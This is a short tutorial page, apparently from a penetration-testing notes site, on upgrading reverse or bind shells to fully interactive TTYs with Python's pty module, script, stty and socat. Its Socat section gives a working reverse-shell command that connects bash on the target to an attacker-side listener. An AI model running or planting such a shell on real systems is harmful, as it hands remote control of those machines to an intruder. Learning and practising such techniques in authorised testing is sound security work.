---
menu: Upgrade to Full TTY
title: Upgrade Simple Shells to Fully Interactive TTYs
description: Upgrade a reverse shell to a full TTY with Python 3 or script, then fix Ctrl+C, tab completion, colors and the terminal size with stty.
weight: 402
---

# Upgrade to Fully Interactive TTYs

## At a Glance

More often than not, reverse, or bind shells are shells with limited interactive capabilities. Meaning no job control, no auto-completion, and, most important, poor signal handling: `Ctrl+C` kills the connection instead of the running command. To fully leverage the shell it is convenient to upgrade to an interactive TTY with extended features.

```sh
# 1. Remote shell: spawn a TTY
python3 -c 'import pty; pty.spawn("/bin/bash")'

# 2. Press Ctrl+Z to background it, then in the local terminal
stty size
stty raw -echo && fg

# 3. Press Enter, then in the remote shell
export TERM=xterm-256color
stty rows 40 cols 132
```

Replace `40` and `132` with the rows and columns printed by `stty size`.

{{<note>}}
To check if the shell is a TTY shell use the `tty` command.
{{</note>}}

## Spawn a TTY

Any of these is enough for commands that require a terminal, like `sudo` or `ssh`. `Ctrl+C` still kills the connection until the [terminal is fully interactive](#fully-interactive-tty).

### Python PTY Module [^python-pty-module]

Spawn `/bin/bash` using [Python's PTY module](https://docs.python.org/3/library/pty.html), and connect the controlling shell with its standard I/O.

```sh
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Use `python` instead on older systems without `python3`.

### Shell to Bash

Without Python, upgrade from shell to bash with `script`[^script].

```sh
SHELL=/bin/bash script -q /dev/null
```

## Fully Interactive TTY

Background the current remote shell (`^Z`), check the size of the **local** terminal, update its line settings with `stty`[^stty] and bring the remote shell back.

```sh
stty size
stty raw -echo && fg
```

Keep `stty raw -echo` and `fg` on the same line. In zsh, the default shell in Kali and macOS, `fg` doesn't run if it's entered separately.

Press `Enter` to get the prompt back, then set the terminal type and size in the remote shell. Without them the size is `0 0`, and full-screen programs like `vim` or `less` don't display properly.

```sh
export TERM=xterm-256color
stty rows 40 cols 132
```

If the output is still misaligned, run `reset`. It needs `TERM` to be set, otherwise it fails with `unknown terminal type`.

### Exit the Shell

After `exit`, the local terminal is still in raw mode. If `Enter` stops working, press `Ctrl+J` instead. Once back in the local shell, restore the terminal.

```sh
stty sane
```

## Socat [^socat]

If `socat` is available on both ends, it provides an interactive TTY from the start.

Listener:

```sh
socat file:`tty`,raw,echo=0 tcp-listen:{{< param "war.lport" >}}
```

Remote host:

```sh
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{{< param "war.lhost" >}}:{{< param "war.lport" >}}
```

Set the [terminal type and size](#fully-interactive-tty) here too.

[^python-pty-module]: “Pty — Pseudo-Terminal Utilities.” Python 3 Documentation, https://docs.python.org/3/library/pty.html.
[^script]: “Script.” Linux Manual Page, https://man7.org/linux/man-pages/man1/script.1.html.
[^stty]: “Stty.” Linux Manual Page, https://man7.org/linux/man-pages/man1/stty.1.html.
[^socat]: “Socat.” Socat Manual Page, http://www.dest-unreach.org/socat/doc/socat.html.
